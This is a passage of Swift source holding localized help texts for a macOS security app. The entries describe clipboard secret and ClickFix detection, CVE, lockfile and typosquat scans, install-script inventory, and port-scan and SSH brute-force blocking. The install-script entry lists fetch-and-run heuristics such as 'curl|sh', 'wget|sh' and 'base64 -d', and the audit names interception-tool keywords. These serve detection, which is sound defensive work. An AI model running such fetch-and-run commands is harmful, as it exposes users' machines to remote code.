                recommendation: "Use it to review what happened after an automatic cutoff, or to compare detection trends by category and time range."
            ),
            LocalizedEntry(
                id: "feat_notification_history",
                title: "Notification History (Past Week)",
                summary: "Keeps every notification RoamSwitch has sent for 7 days so you can review alerts you missed. Events recorded to history without a banner, such as an EICAR test signature detection, also appear here. Available in the free edition.",
                details: """
                • Open: Mac Security Audit → "🔔 Notification History…".
                • Retention: 7 days; older entries are pruned automatically whenever a new one is recorded.
                • Contents: time, title, and body, including threat alerts, Link Guard connection events, ClickFix and secret-key detections, and automatic cutoffs.
                • EICAR test signature: the harmless industry test file isn't a real threat, so it is neither quarantined nor blocked and no banner is shown; it is only recorded here. This is the same for download protection, quick scans, and scheduled scans.
                • Language: titles and bodies are shown in the language the app is set to now, not the one in effect when they were recorded. Protection-level switches and the watchdog's automatic-restart notices are kept too. Notifications recorded before this was supported stay in the language they were recorded in.
                • An AI assistant can read it via the MCP tool `get_notification_history`.
                • Alerts of the same kind: alerts of the same kind that differ only in their values (a port number, an address) get a banner and a sound once per 10 minutes. The ones held back are still recorded here every time. Protected detections (feat_automation_safety) and isolation-state notices are never held back by this.
                """,
                recommendation: "If you missed a notification while away or busy, check it here."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_auditor",
                title: "Clipboard Protection (API Key Paste Warning & ClickFix Command Removal)",
                summary: "Watches the clipboard on the device only, warns when an API key or private key has been copied so you don't paste it by mistake, and automatically clears the clipboard when you copy a malicious command that a scam site wants you to run (ClickFix). On by default in the free edition.",
                details: """
                • Monitoring: checks the clipboard for changes about once per second. Contents are never sent anywhere or stored.
                • Keys detected: OpenAI, Anthropic, GitHub, AWS, Hugging Face, Google AI / Gemini, Slack, and Stripe API keys and tokens, plus RSA / SSH private keys. Also cryptocurrency wallet seed phrases (BIP39) and Bitcoin private keys (WIF/BIP32) — both checksum-verified to keep false positives low.
                • For secret keys: notification only ("Confidential Key Detected in Clipboard"); the clipboard isn't cleared, since a leaked key can still be revoked and rotated afterwards.
                • For ClickFix commands: notification ("Suspicious Command Detected in Clipboard") and the clipboard is cleared immediately, stopping the paste wherever it was headed: Terminal, Script Editor, Spotlight, or elsewhere. It complements feat_clickfix_guard, which watches shell history.
                """,
                recommendation: "After copying an API key, be careful where you paste it, especially AI chats and web forms. If you shared one by mistake, revoke and reissue it right away."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_audit_tool",
                title: "Manual Secret / API Key Leak Audit (Paste Text or Scan a Whole Folder)",
                summary: "An on-demand audit tool that checks pasted text instantly or scans a folder recursively, showing line numbers, masked values, and revocation steps for each key type. Available in the free edition.",
                details: """
                • Open: Malware Protection → "🔑 Manually Audit Secret/API Key Leaks…", or the MCP tool `audit_secrets` (with `text` or `path`).
                • Method: regular expressions plus Shannon entropy scoring. Detected values are shown masked.
                • Folder scan: `.git`, `node_modules`, `target`, `vendor`, `dist`, `build`, `__pycache__`, and `venv` are skipped automatically, as are files over 2 MB and binaries.
                • Permission notice: choosing a protected folder such as Desktop or Downloads first shows a one-time explanation of why access is needed and that the scan is Zero Telemetry, before macOS's prompt.
                • `audit_secrets` has an optional boolean argument `include_build_output` for a directory path. The recursive folder scan does not read dist and build, so that generated code is not reported twice, which left the files a website publishes unchecked. With `include_build_output` set to true it also reads the project's dist, build, out, .next/static, .output/public, .svelte-kit/output, public and static folders (or the folder itself when it has none of them) and looks for embedded API keys, private keys and cryptocurrency keys, JWTs, and source maps (.map files) that should not sit in production, and adds `buildOutput` to the result. A found value is shown as its first 4 characters and its length only. The limits are 5 MB per file, 200 MB in all and 20,000 files. A symbolic link is followed only when it stays inside the folder.
                • Runs on a background thread without freezing the UI. Nothing is sent anywhere.
                """,
                recommendation: "Use it before publishing a repository or pasting code into an AI chat."
            ),
            LocalizedEntry(
                id: "feat_package_cve_scan",
                title: "Package CVE Scan (Homebrew + 7 Ecosystems incl. npm / PyPI / crates.io, Zero Telemetry)",
                summary: "Checks installed Homebrew packages and the dependency lockfiles in project folders you choose against known-CVE maps kept on the device. The scan itself makes no network requests. Available in the free edition.",
                details: """
                • Open: Malware Protection → "📦 Package CVE Scan (Homebrew)…". For dependencies, add project folders in the Dependencies tab.
                • Homebrew: `brew list --versions` is matched against a formula-to-CPE table generated from real NVD data. Findings carry a confidence level: confirmed (verified table) or gray (unverified keyword match that may be a false positive).
                • Dependencies: parses package-lock.json / requirements.txt / Pipfile.lock / poetry.lock / Cargo.lock / Gemfile.lock / composer.lock / go.sum / pom.xml and checks them against known-CVE maps for npm, PyPI, crates.io, RubyGems, Packagist, Go, and Maven (from OSV.dev, CVSS 7.0 or higher).
                • Data delivery: the CVE maps are fetched about once a week from a signed manifest, receive-only. Until fetched they show as not yet downloaded and detect nothing.
                • MCP tools: `run_package_cve_scan` (Homebrew) and `run_package_cve_scan_languages` (dependencies, `watchedFolders` argument).
                • When nothing was checked: with no Homebrew, a failing brew or no packages, the window shows a grey "nothing was checked" instead of the green "nothing found" (homebrewInventory of `run_package_cve_scan` is brew_missing or brew_failed). When updating the CVE data fails, the window and the menu show when it last updated and why it failed, and it is also in feedUpdates of `get_guard_status`.
                • When the updates stop: if the updater has not checked a feed in use for a week (two weeks for the two CVE maps, which are fetched weekly; a failed check counts as a check), the menu shows a warning line naming the feed and when it was last checked. In `get_guard_status` the guard signedUpdates is off with the reason state_stale, and that feed has stale: true in feedUpdates. The feeds are the package CVE map and the web rules, the link list while the link guard's automatic updates are on (Pro), and the active-scan CVE map while the active scan is on. Restarting RoamSwitch checks at once. A feed that was never checked is not counted as stopped; the windows show "Not updated yet".
                • Automatic check (Pro, on by default): without opening the window or using MCP, when a lockfile of a registered project folder has been written and the writing has gone quiet, shortly after start, and once a day, it checks the dependencies for a vulnerability that CISA confirms is exploited (KEV) or whose EPSS is 0.9 or more and that no risk acceptance in force covers, and notifies you (the CVE maps and the KEV list change daily, so an unchanged lockfile can become affected). Nothing is sent. One notification per look; what was announced is not repeated (it is told again if it was fixed and comes back). An ecosystem without a CVE map is treated as not checked and says nothing, and while no folder is registered it does nothing (reason no_folders_registered). Turn it off with “Check dependency vulnerabilities automatically (Pro)” in the menu; its state is dependencyWatch in `get_guard_status`. The Linux edition has the same feature (the daemon does it, with no Pro distinction).
                • Node.js itself: Node.js that neither Homebrew nor MacPorts owns (the official installer, nvm, fnm, Volta, asdf, mise or n, a tarball under /opt and the like) is checked too. The version is read without running the binary, added to the Homebrew list as `node <version>` and matched against the node rows of the same map. On a Mac without Homebrew, what was found still counts as checked.
                • PHP itself: PHP that neither Homebrew nor MacPorts owns (MAMP, XAMPP, a tarball or source build under /usr/local or /opt, phpbrew, asdf, phpenv or mise) is checked too. The version is read without running the binary, added to the Homebrew list as `php <version>` and matched against the php rows of the same map.
                • Tier: each finding in the MCP result carries tier (kev = on CISA's KEV list, epss_high = EPSS 0.9 or more, info = everything else). `format: "sarif"` returns SARIF 2.1.0.
                """,
                recommendation: "Run the Homebrew scan regularly, register active projects in the Dependencies tab, and update packages with serious CVEs promptly."
            ),
            LocalizedEntry(
                id: "feat_lockfile_tamper_guard",
                title: "Dependency Lockfile Tamper Monitoring (Lockfile FIM, Pro)",
                summary: "Continuously watches package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json via a SHA-256 baseline, detecting external tampering via CI or the supply chain. Pro only.",
                details: """
                • How to open: toggle via the menu bar item "🔔/✅ Periodically monitor dependency lockfiles for tampering (Pro)".
                • Watched files: the same project folders registered in the Package CVE Scan window's "Dependencies" tab — no separate watched-folder list.
                • Detection: a CryptoKit SHA-256 baseline diff, with near-real-time FSEvents detection plus an hourly backstop scan.
                • Notification urgency: if npm/yarn/pnpm itself is running at detection time, it's recorded in notification history with a quiet, non-critical alert; otherwise it's a standard critical alert. Detection itself is never skipped either way.
                • Automatically disabled if the Pro license is lost.
                • Accepting changes: the baseline never advances on its own. For a change you made yourself (e.g. npm install), choose "Update lockfile baseline to current state…" in the menu bar to make the current state the baseline. Already-announced changes are saved, so the same notification is not repeated after relaunching the app.
                • With no watched folder registered, nothing is watched. The menu item shows "No folders to watch" and the guard is off in `get_guard_status` (reason no_folders_registered). Register your project folders in "Package CVE scan".
                """,
                recommendation: "Register important projects in the Package CVE Scan window's \"Dependencies\" tab and leave this on (the default once Pro is active)."
            ),
            LocalizedEntry(
                id: "feat_package_lifecycle_script_scan",
                title: "Install Script Inventory (npm package.json lifecycle scripts, Pro)",
                summary: "Lists preinstall/install/postinstall/prepare scripts declared by package.json files under node_modules. Meant to surface code that runs unconditionally at npm install time — not a threat verdict. Pro only.",
                details: """
                • How to open: menu "Malware Protection" → "📦 Package CVE Scan (Homebrew)..." → the "Install Scripts (npm) (Pro)" tab. Scans the same project folders as the "Dependencies" tab.
                • Scope: one level under node_modules (plus one extra level for @scope/ packages). Never descends into a package's own nested node_modules.
                • Reference-only danger markers: commands matching curl|sh, wget|sh, eval(, base64 -d, or node -e get a ⚠️ badge — a lightweight heuristic, not a verdict; many legitimate scripts (native module builds, etc.) also match.
                • No network connection at all, and nothing is ever executed — a purely static inventory.
                • Difference from the reviewed state: press “Mark the current state as reviewed” to record the packages as they are now (script commands as hashes only, and whether a package carries compiled code). From the next listing on, packages that gained install-time code since then are shown: a script added, a script whose command changed, compiled code added (`binding.gyp`, `.node`, `.so`, `.dylib`, `.dll` or an executable), and a new package that brings either. Scripts and packages that are gone are not shown. Only a person can mark the state as reviewed; neither the listing nor the MCP tool does (the MCP result carries `drift` and `baselineAcceptedAt`). The record is `~/Library/Application Support/RoamSwitch/package_install_baseline.json` (mode 0600).
                • MCP tool: `run_package_lifecycle_script_scan` (`watchedFolders` argument, Pro only).
                • Automatic check (Pro, on by default): without using the window or MCP, it checks the registered project folders by itself when package.json, a lockfile or node_modules/.package-lock.json changes and goes quiet, shortly after startup, and once a day. It looks for growth in code that runs at install time and for dependency names that resemble well-known packages, and notifies you (no network, nothing is executed). A folder with no confirmed state is not compared; you are told once to review and record it. Only a person can mark a state as confirmed; the automatic check never moves that record. A menu item turns it off.
                """,
                recommendation: "For any script flagged ⚠️, check whether the package genuinely needs it — pay particular attention to postinstall scripts from unfamiliar packages."
            ),
            LocalizedEntry(
                id: "feat_npm_audit_signatures",
                title: "npm Signature / Provenance Verification (npm audit signatures, opt-in, Pro)",
                summary: "Contacts the npm registry to verify installed packages' signatures/provenance. The only feature in RoamSwitch that talks to npmjs.com — off by default, requiring explicit opt-in plus a per-run confirmation. Pro only.",
                details: """
                • How to enable: the "Enable npm signature verification" toggle in the "📦 Package CVE Scan" → "npm Signature Verification (opt-in) (Pro)" tab. This only unlocks the "Run Audit" button for each project folder — it never sends anything on its own. Every run is confirmed with "Contact the npm registry?".
                • What it does: runs `npm audit signatures` with the target folder as the working directory, contacting the npm registry (registry.npmjs.org). This is the only RoamSwitch feature that talks to npmjs.com.
                • Output: npm's own command output is shown verbatim (never hand-interpreted). A non-zero exit code, or wording like "invalid"/"missing registry signature" in the output, gets a lightweight attention marker.
                • If the npm command isn't found, a message prompts installing Node.js/npm.
                • MCP tool: `run_npm_audit_signatures` (`directory` argument, double-gated on Pro plus the opt-in toggle). `directory` is accepted only inside a project folder registered in RoamSwitch. npm runs with the registry pinned to registry.npmjs.org, ignoring user/project npm configuration, under a 90-second timeout.
                """,
                recommendation: "Enable this only for a pre-deploy dependency audit or when investigating a suspected supply-chain compromise — it doesn't need to stay on all the time."
            ),
            LocalizedEntry(
                id: "feat_npm_sandboxed_install",
                title: "Sandboxed npm/pnpm Install (roamswitch-npm, Pro)",
                summary: "A real intervention wrapper — not just detection — that confines only the preinstall/install/postinstall/prepare script execution inside a network-denied sandbox (sandbox-exec), actually running the install on your behalf. Pro only.",
                details: """
                • How to enable: the "Install" button in "📦 Package CVE Scan" → "Sandboxed Install (npm/pnpm) (Pro)" places the command-line wrapper `roamswitch-npm` at ~/Library/Application Support/RoamSwitch/bin/.
                • Two-phase flow: ① The download phase runs `npm install --ignore-scripts` / `pnpm install --ignore-scripts` normally, with network access. ② The script phase runs `npm rebuild` / `pnpm rebuild` (plus `run prepare` if the root declares one) under a sandbox-exec profile with `(deny network-outbound)`.
                • Sandbox mechanism: the Linux version uses bwrap for filesystem restriction, but since macOS has no equivalent technology, this uses network blocking instead, verified to actually work on real hardware (`(allow default)` + `(deny network-outbound)`). File reads/writes and spawning child processes are not restricted.
                • Shell alias: two alias lines routing `npm`/`pnpm` through the wrapper can be appended to your shell config file (optional, only appended — existing content is left unchanged).
                • Preview: before running, you can list the project folder's lifecycle scripts (the same scanner "Install Script Inventory" uses).
                • If sandbox-exec is unavailable or fails, this never silently falls back to running unsandboxed. yarn is not supported. There's no GTK/MCP tool — it's a command-line tool used from a terminal.
                """,
                recommendation: "For projects containing unfamiliar packages, or projects fetched from external sources, use `roamswitch-npm install` in place of a regular npm/pnpm install."
            ),
            LocalizedEntry(
                id: "feat_typosquat_guard",
                title: "Typosquat Detection (npm/pnpm package.json, Pro)",
                summary: "Checks package.json dependency names against a list of popular npm package names by edit distance (Levenshtein 1-2), flagging possible typosquatting such as expres→express or loadash→lodash. The app itself makes no network connections to do this. Pro only.",
                details: """
                • Scope: only the project's own package.json dependencies/devDependencies/optionalDependencies (peerDependencies is out of scope). node_modules (already-installed transitive dependencies) is deliberately out of scope too — a typo is introduced at the moment a human adds a dependency to package.json.
                • Matching logic: a standard Levenshtein-distance DP implementation checks each dependency name against a list of popular npm package names. Scoped packages (`@scope/pkg`) compare by their base name (`pkg`). Candidates whose length differs by more than 2 are skipped by a cheap pre-filter. The threshold is edit distance up to 2 for popular names of 8+ characters, distance 1 only for shorter names.
                • Match with the js tail removed: a dependency name ending in `js` or `.js` (nodemonjs, zustand.js) is also compared, with the tail removed, against each popular name with its tail removed (adding the tail pushes the plain distance past the threshold). Only the name being checked needs the tail: a real `chart` or `core` is not treated as a look-alike of `chart.js` or `core-js`. Names ending in `-js` or `_js` (postcss-js) are left out of this second match.
                • How the list stays current: the popular-package-name list checked against is distributed by `PackageCveMapUpdater` via the same receive-only, Ed25519-signed manifest (fetched about once a week) as the CVE maps (a build-time embedded seed plus a two-tier override, preferring whichever has the newer `mapVersion`). The list can be refreshed without waiting for an app release.
                • Reference information, not a verdict — a known allowlist suppresses some legitimate look-alike packages (e.g. preact), but it isn't exhaustive.
                • How to open: "📦 Package CVE Scan" → "Typosquat Detection (Pro)" tab, targeting the same project folders as the "Dependencies" tab. MCP: `run_typosquat_scan` (`watchedFolders` argument, Pro only).
                • Automatic check (Pro, on by default): without using the window or MCP, it checks the registered project folders by itself when package.json, a lockfile or node_modules/.package-lock.json changes and goes quiet, shortly after startup, and once a day. It looks for growth in code that runs at install time and for dependency names that resemble well-known packages, and notifies you (no network, nothing is executed). A folder with no confirmed state is not compared; you are told once to review and record it. Only a person can mark a state as confirmed; the automatic check never moves that record. A menu item turns it off.
                """,
                recommendation: "Double-check any ⚠️-flagged dependency for an actual typo — pay particular attention to unfamiliar package names."
            ),
            LocalizedEntry(
                id: "feat_dependency_source_scan",
                title: "Dependency Source Check (pip / npm, Pro)",
                summary: "Reads project files for settings that allow dependency confusion (a public package taking the place of a private one with the same name): pip's extra-index-url, and npm scopes installed from a private registry that no .npmrc pins.",
                details: """
                • What it reports: (1) `pip_extra_index_url` — an `--extra-index-url` / `extra-index-url` line in requirements*.txt, pip.conf, pyproject.toml or uv.toml. pip asks that index and PyPI and takes the highest version, so a same-named public package with a higher version wins. (2) `npm_scope_not_pinned` — an npm lockfile (package-lock.json, npm-shrinkwrap.json, yarn.lock v1, pnpm-lock.yaml) resolves packages of an @scope from a registry other than npmjs.org, and no .npmrc in the project, in the folders above it up to the registered folder, or in your home folder maps that scope with `@scope:registry=`.
                • What it does not do: it never asks a registry whether a name is free to claim, sends no network request and runs nothing. A finding is a warning about a setting, not proof of an attack; a private index that is the only place those names exist is still listed. Credentials inside a URL are dropped, only the host is shown.
                • Not covered: unscoped npm packages from a private registry (no .npmrc key can pin them), yarn Berry lockfiles (they do not record the source), Poetry sources, uv `[[tool.uv.index]]`, and index URLs that are not http(s).
                • How to open: "📦 Package CVE Scan" → "Dependency sources (Pro)" tab, targeting the same project folders as the "Dependencies" tab. MCP: `run_dependency_source_scan` (`watchedFolders` argument, Pro only).
                """,
                recommendation: "For pip, prefer a single `--index-url` that points at a private index mirroring PyPI over `--extra-index-url`. For npm, add `@scope:registry=<your registry>` to the project's .npmrc for every private scope."
            ),
            LocalizedEntry(
                id: "feat_port_scan_guard",
                title: "Incoming Port Scan Detection (Auto-Block, Pro)",
                summary: "Detects and notifies about a source IP that has connected to many different ports (15 or more) in a short time (5 minutes) — the classic signature of reconnaissance tools like nmap/masscan. A detected scan source is automatically blocked for 10 minutes by default. Pro only.",
                details: """
                • How it works: the privileged helper watches pf (packet filter) logs via `tcpdump -i pflog0` and flags a source IP that reaches enough distinct destination ports within a short window. Detection is based purely on log records; it never modifies or inspects the traffic content itself. Corresponds to the Linux edition's `port_scan_detect.rs` (nftables `log` + `journalctl`).
                • Auto-block: a detected scan source is added to a pf rule and blocked for 10 minutes by default via `PFRulesetCoordinator`. Auto-block can be toggled independently of the detection feature itself.
                • Notifications: a macOS notification fires on every detection (and block), and it's also recorded in the unified incident timeline.
                • How to open: menu bar → “Ports & Devices Monitor” → “🔍 Incoming Port Scan Detection (Pro)”. Both enabling and disabling go through a confirmation dialog. It turns on automatically when Pro is activated (a choice to turn it off is kept). While the privileged helper is not approved yet, nothing happens, and it starts by itself once the helper is approved. Only the auto-block can be switched off separately, with “Auto-block incoming port scan sources (10 min)” in the same menu.
                """,
                recommendation: "There is no per-IP allowlist, and a block clears automatically after 10 minutes. If you regularly run a legitimate scanning tool at home or work (asset inventory, vulnerability scanning, etc.), consider turning off auto-block (keeping detection/notification only) while it runs, to avoid repeated false-positive blocks."
            ),
            LocalizedEntry(
                id: "feat_ssh_guard",
                title: "SSH Brute-Force Detection and Blocking (Pro)",
                summary: "Only while Remote Login (SSH) is on, reads the sshd log, detects sources that fail to log in many times in a short period, and notifies you. By default it blocks new SSH connections from such a source for one hour (4 times longer each time it repeats, up to 7 days). Pro only.",
                details: """
                • How it works: the privileged helper reads sshd lines through `log stream` (the unified log). Nothing is read on a Mac where Remote Login is off (once a minute it only checks whether the service is loaded). Because the user name in a log line is chosen by the attacker, the helper does not interpret the lines itself; a separate, privilege-dropped process does. The source address is read from the end of the line (the part sshd writes itself), so a fake address placed in a user name cannot get a third party blocked. Lines written by something other than sshd (for example `logger -t sshd`) are ignored.
                • Failures counted: `Failed password`, `Invalid user`, a disconnect before authentication, and `maximum authentication attempts exceeded`. One attempt shows up on several lines, so it is not counted twice, and `Failed publickey` is not counted. Default: 6 within 10 minutes. IPv6 is counted per /64.
                • Blocking: a pf rule drops only new connections (SYN) to the SSH ports (22 and any Port in sshd_config). Established sessions are not cut. The gateway, DNS and this Mac's own address are never blocked. It is kept apart from the port-scan block, the VPN kill switch and the port block, so none breaks another. It never starts a network isolation (Air-Gap). Expired blocks are lifted by a sweep every minute, so a block can run up to a minute long.
                • Exemptions: sources on your exemption list (IP/CIDR), sources with an SSH connection open right now, and sources that logged in with a public key within 30 days are never blocked. On a Mac where fail2ban, sshguard or DenyHosts is running, blocking is left to it and you are only notified.
                • Notifications: only when a source is blocked, and when a login succeeds from a source that had been failing (critical; the session is not cut), grouped per source. A single failure never notifies. Logins (Accepted) are recorded with source, account, authentication method and key fingerprint (latest 200) and also feed the clue in file-tamper notifications. ATT&CK: T1110.
                • How to open: menu bar → “Ports & Devices Monitor” → “🔑 SSH Brute-Force Detection and Blocking (Pro)”. Limits, the exemption list and the list of blocked sources (with release) are in “SSH Brute-Force Blocking Settings…”. Turns on automatically when Pro is activated (a choice to turn it off is kept). MCP: `get_ssh_guard_incidents` (read-only).
                • Limiting SSH sources (Pro, off by default): in “SSH Brute-Force Blocking Settings…”, “Limit SSH sources” takes the IP addresses or ranges you allow (IPv4 and IPv6, CIDR works, up to 64 lines). When it is on, pf refuses new connections (SYN) to the SSH ports from any source that is not on the list. Sessions that are already open are not cut. This Mac itself and loopback are allowed without being listed. The privileged helper refuses to turn it on when the list is empty or when a login that is open now is not on the list (the app's own check is not trusted). If the rule does not load into pf, it is not shown as on. Connections through a VPN (such as Tailscale) are judged by their source address, so add the range you need (100.64.0.0/10 for Tailscale). The state comes back after the helper restarts and after a reboot, and a Port line added to sshd_config is followed within a minute. No pass rule is added, so it cannot get through a VPN kill-switch. It is a separate rule from the brute-force bans and the two do not affect each other. If Pro ends it is not removed automatically, and you can always remove it yourself with “Stop limiting”.
                """,
                recommendation: "If your own address changes when you travel, log in once with a public key first or put the range on the exemption list, so you are not blocked by mistake. If you are blocked, release it from the list in the settings window. Switching from password authentication to public-key authentication only makes brute force pointless."
            ),
            LocalizedEntry(
                id: "feat_sensor_pairing",
                title: "RoamSwitch Sensor Pairing (Pairing-Code, Pro)",
                summary: "Manages mutual-trust pairing with a separate product, “RoamSwitch Sensor” (a dedicated active-audit hub), on the same LAN. Uses an active pairing-code flow the Sensor issues — no mDNS auto-discovery, since a Sensor is assumed to run at a fixed IP. Pro only.",
                details: """
                • How it works: generates and persists this device's own Ed25519 key pair. To pair, this device connects to the Sensor's TCP listener (port 50543) with a one-time pairing code the Sensor operator issued (expires 10 minutes after issue), plus this device's own address/hostname. If the code is valid, the Sensor adds this device's public key to its trusted list.
                • Requesting an audit: once paired, “Request Audit from Sensor” asks the Sensor to run an active audit (reachability verification). Since the Sensor generates results asynchronously, this device's own always-on privileged helper polls for the result every 5 minutes, up to 5 times. Retrieved results are saved on this device too and shown under “Audit Results” in the settings screen.
                • How to open: menu bar → “Ports & Devices Monitor” → “🔍 RoamSwitch Sensor Pairing…”. Shows this device's own public key/address (with a copy button), paired Sensors (with an Unpair button), a pairing-code entry form, and the audit-results list.
                • Uses the same TCP control protocol as the Linux edition (`roamswitch-core::sensor_pairing`) — port 50543, newline-delimited JSON, Ed25519 signatures.
                • Transport protection (TLS): the control API is reached over TLS 1.3 and the Sensor's certificate is trusted only by pinning its fingerprint (SHA-256 of the certificate; no CA or host-name validation). When pairing, you type in the fingerprint shown on the Sensor's own screen (it is never fetched over the network). The pair request is bound to that fingerprint and to this device's key with a signature, so a man-in-the-middle presenting a different certificate fails. If the Sensor regenerates its certificate (tls rotate), connections are refused and you must re-pin with “Register / update fingerprint” using the new value from the Sensor's screen (never automatic). A Sensor paired before pinning existed keeps using plaintext (with a warning in the window); there is no automatic fallback to plaintext when TLS fails.
                """,
                recommendation: "Only use a pairing code that was actually issued from the operator screen of a Sensor you set up yourself. If asked to enter an unfamiliar code, don't pair — check with whoever administers the network instead."
            ),
            LocalizedEntry(
                id: "feat_security_health_checker",
                title: "Mac Security Audit (Score & Fix Steps)",
                summary: "Checks your Mac in areas such as system hardening, network defense, authentication and access control, port exposure, malware protection, and physical device defense, and shows a 0-100 score, a grade, and steps to fix each failing item. Available in the free edition.",
                details: """
                • System hardening: 1. FileVault, 2. SIP (System Integrity Protection), 3. Gatekeeper, 4. automatic security updates, 5. Apple XProtect, 6. backup (Time Machine's newest backup is within 7 days; restorability is not tested).
                • Network defense: 7. macOS firewall, 8. stealth mode, 9. Wi-Fi encryption strength, 10. ARP spoofing monitor, 11. gateway ARP lock, 12. proxy auto-discovery (WPAD / PAC).
                • Authentication & access control: 13. SSH remote login configuration (root login disabled, key-only auth), 14. sudo privilege escalation (`NOPASSWD` audit), 15. AI agent credential files.
                • Services & port exposure: 16. exposed ports.
                • Malware & download protection: 17. Web & Mail Protection, 18. DNS Threat Protection, 19. phishing & malicious link protection (Safari fraudulent website warning).
                • Physical ports & devices: 20. Unauthorized USB / BadUSB physical port guard, 21. macOS accessory connection protection.
                • Not applicable: firewall and stealth on a trusted network, SSH when remote login is off, and the sudo audit before the helper connects are excluded from the score.
                • 22. Added trusted certificates (certificate authorities) (`trust_anchors`, network defense): reads `security dump-trust-settings` for the user domain and the administrator domain. A certificate has trust settings there only when a person, an administrator or a profile set one, so the listed certificates are the ones somebody added; Apple's own roots are not counted, and a certificate whose trust result is "deny" (a distrust) is not counted. If an added certificate's name looks like an interception tool (mitm, proxy, charles, fiddler, burp, portswigger, zscaler, netskope, squid, inspection, sslsplit), the check fails and names it (at most 3 names). Any other added certificate (a company root, mkcert) is shown as information and the check passes (fine if you set them up yourself). If the command cannot be read, the check is "could not be verified". Why: a proxy that reads encrypted traffic, passwords and API keys included, needs the Mac to trust its certificate authority. It cannot see a certificate an application carries for itself or when a certificate was added, and a new one is not notified as it appears. Detection coverage: T1553.004 (partial). It changes nothing and sends nothing.
                • 23. Likely-exploited vulnerabilities (installed software) (`package_cve_exposure`, system hardening): checks the Homebrew packages and PHP. The Homebrew packages read with `brew list --versions` are matched against the signed known-CVE data (for Homebrew) that the updater delivers and against the CISA KEV list that arrives daily. It fails when a vulnerability that CISA has confirmed as exploited (KEV), or one with an EPSS of 90% or more, remains in an affected version, and it names the package and CVE id (up to 3 in the status line). Findings under a risk acceptance that has not expired are not counted. For PHP it reads the version of the executables in Homebrew, MAMP, Herd and PATH and the settings of php.ini, FPM and Apache. PHP fails for a version before the fix (the two critical vulnerabilities CVE-2026-109618 and CVE-2026-109619, fixed in 8.2.35, 8.3.36, 8.4.27 and 8.5.12; 8.1 and older have no fix) or for the conditions of CVE-2026-115560 (a php_binary or php_serialize setting, application code that switches it with ini_set(), and upload_progress on, all at once; no fix yet). Findings of medium severity or lower, such as mod_php or upload_progress being on, do not fail it. A Homebrew php that the data lists is counted from the data, not twice. PHP executables are started only to print their version. No network connection. The result is kept for 30 minutes, and when it does not finish in 20 seconds the item reads "could not check". With no Homebrew package and no PHP the item is not applicable and does not count toward the score. With no data it also reads "could not check". It cannot see software other than PHP that was not installed with Homebrew, vulnerabilities the data has no row for, or a CVE that entered KEV after the latest KEV list (the detail line shows the data version and the KEV date). PHP session files are read by the Web shell detection scan, not by this item. The status line shows how many of the installed packages the data lists.
                • 24. Exposure through Tailscale (`overlay_exposure`, network defense): checks what the tailnet can see of this Mac when it is in a tailnet. With Tailscale's incoming block (shields up) off, it fails when a risky port (SSH, file sharing, remote control, a database, an AI inference server without authentication and the like) is listening where the tailnet can reach it. Only listeners bound to a wildcard or to a tailnet address (100.64.0.0/10, fd7a:115c:a1e0::/48) count; a listener on the LAN address or on loopback alone does not. It also fails when ngrok or cloudflared runs next to Tailscale (judged by the executable's file name). Advertising an exit node or subnet routes, and Tailscale SSH, are shown as status and never fail it. What it reads: `tailscale status --json` (only whether it is running), `tailscale debug prefs` (only ShieldsUp, AdvertiseRoutes and RunSSH; the rest is dropped and no key is recorded), the list of listening ports, and the names of the running programs. Nothing is sent outside and no setting is changed. When Tailscale is not found or not running the item does not apply and is left out of the score. When a risky port is reachable and shields are down, it also reads `tailscale debug netmap` (only the PacketFilter, the ACL rules this device received, and the number of Peers, the devices this Mac sees, which are only counted and whose contents are not read; the keys in that output are dropped and nothing of it is recorded). A port that those rules limit to specific single devices is shown as "N sources" and is not reported; a port no rule allows is not reported either. But when the number of sources is nearly all of the devices this Mac can see (at least 5 devices, 90% or more), the port is treated as not restricted, is reported, and is shown as "reachable from nearly the whole tailnet". This never means the ACL is correct. When the rules cannot be read with certainty (the command is not allowed or fails, the output is not the expected JSON, a rule uses a wildcard, a range or capabilities), the verdict stays as if there were no ACL, and the port is still reported. The macOS firewall is not accepted as a reason to pass. To block incoming connections, run `sudo tailscale set --shields-up` (connections from this Mac to other devices keep working).
                • 25. SNMP exposure (`snmp_exposure`, port exposure): reads the configuration of the SNMP service (snmpd) that comes with macOS. In /etc/snmp/snmpd.conf and the *.conf files of snmpd.conf.d and snmpd.d, it fails when a line keeps the default SNMP community name and limits neither the source nor the OID (rocommunity, rwcommunity, or a com2sec whose source is default). If snmpd is listening (UDP 161 on a non-loopback address), the warning says that other devices can read its data now; if it is stopped, that they could as soon as it is enabled. The stock configuration passes because it is limited to one OID, and snmpd ships disabled. A listener with a sound configuration (SNMPv3 only, for example) is not a failure. Only the configuration files and the output of `netstat -an -p udp` are read; snmpd is not started and nothing is sent to the network. Community names are never shown or logged. include lines in snmpd.conf are not followed.
                • 26. Trusted-network identity (recorded link) (`trusted_network_identity`, network defense): checks whether the registered network the Mac is on now was registered together with the kind of link it answers on (Open, WPA2, and so on). An older registration with no record is trusted by the gateway MAC alone, so a fake network that claims the same MAC with weaker encryption would go unnoticed, and it fails. It does not apply, and is left out of the score, when the Mac is not on a registered network. Choose "Register again on the current network to record the link" under "Trusted Networks" in the menu to fix it (the name and protection level stay the same). Only the list of registrations on the device and the gateway MAC that is already known are read, and nothing is sent to the network.
                • 27. Alpine map for the container image scan (`container_image_map`, system hardening): checks whether the signed Alpine map that the MCP tool `run_container_image_scan` compares an Alpine image with is installed. The app installs the map once a week. While it is not installed, an Alpine image is answered "not checked" (`no_map`), which must not be read as "nothing found". It does not apply, and is left out of the score, when docker is not installed. Only one local file is read, nothing is sent to the network, and no image scan is run.
                • Grades: 100 = S, 85-99 = A, 70-84 = B, below 70 = C. Also available via the MCP tool `get_security_report`.
                • Score and presets: the score is counted against the "Maximum security" preset as the ideal. A protection that the settings presets switch counts as passed when it is on and as failed when it is off. A protection that an existing item already checks is not counted twice. Protections that need Pro, or whose prerequisites are not met, are not applicable. The item "Gap to the preset" (`preset_gap`) is not part of the score; it lists the difference between the selected preset and "Maximum security". A lower score with a lighter preset is the correct behavior.
